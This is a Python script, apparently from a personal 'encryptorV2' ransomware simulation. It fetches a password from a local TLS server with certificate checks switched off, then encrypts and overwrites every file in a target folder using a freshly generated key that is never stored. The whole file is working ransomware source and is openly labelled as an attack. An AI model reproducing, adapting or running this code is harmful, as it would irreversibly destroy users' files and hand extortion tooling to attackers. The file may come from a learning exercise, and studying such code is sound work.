import socket
import ssl
import json
import os
from cryptography.fernet import Fernet

def start_ransom_attack(target_dir="C:/Users/hiwot/Git projects/encryptorV2/To_encrypt", server_host='localhost', server_port=8443):
    # 1. Connect via SSL Socket (client-side)
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    
    # Disable hostname verification for local dev simulation only
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE
    
    try:
        with context.wrap_socket(socket.socket(), server_hostname=server_host) as ssock:
            print(f"[CLIENT] Connecting to {server_host}:{server_port}...")
            
            # Handle SSL handshake errors gracefully (common in local dev)
            ssock.connect((server_host, server_port))
            
            # 2. Receive the Secret Password from Server
            data = b""
            while True:
                chunk = ssock.recv(4096)
                if not chunk: break
                data += chunk
            
            message = json.loads(data.decode('utf-8'))
            secret_password = message['password']
            
            print(f"[CLIENT] Received password from server.")

    except Exception as e:
        print(f"[CLIENT] Connection failed: {e}")
        return

    # 3. Create AES Key (Fernet uses AES-CTR with HMAC-SHA256)
    fernet_key = Fernet.generate_key()
    cipher_suite = Fernet(fernet_key)

    # 4. Encrypt Files in Target Directory
    print(f"[CLIENT] Scanning directory: {os.path.abspath(target_dir)}")
    
    for filename in os.listdir(target_dir):
        file_path = os.path.join(target_dir, filename)
        
        if os.path.isfile(file_path):
            try:
                # Read original content
                with open(file_path, 'rb') as f:
                    original_content = f.read()

                # Encrypt content
                encrypted_content = cipher_suite.encrypt(original_content)

                # Overwrite file (Ransomware behavior)
                with open(file_path, 'wb') as f:
                    f.write(encrypted_content)

                print(f"[CLIENT] Encrypted: {filename}")
                
            except Exception as e:
                print(f"[CLIENT] Error processing {filename}: {e}")

    print("[CLIENT] Attack complete.")

if __name__ == "__main__":
    start_ransom_attack()
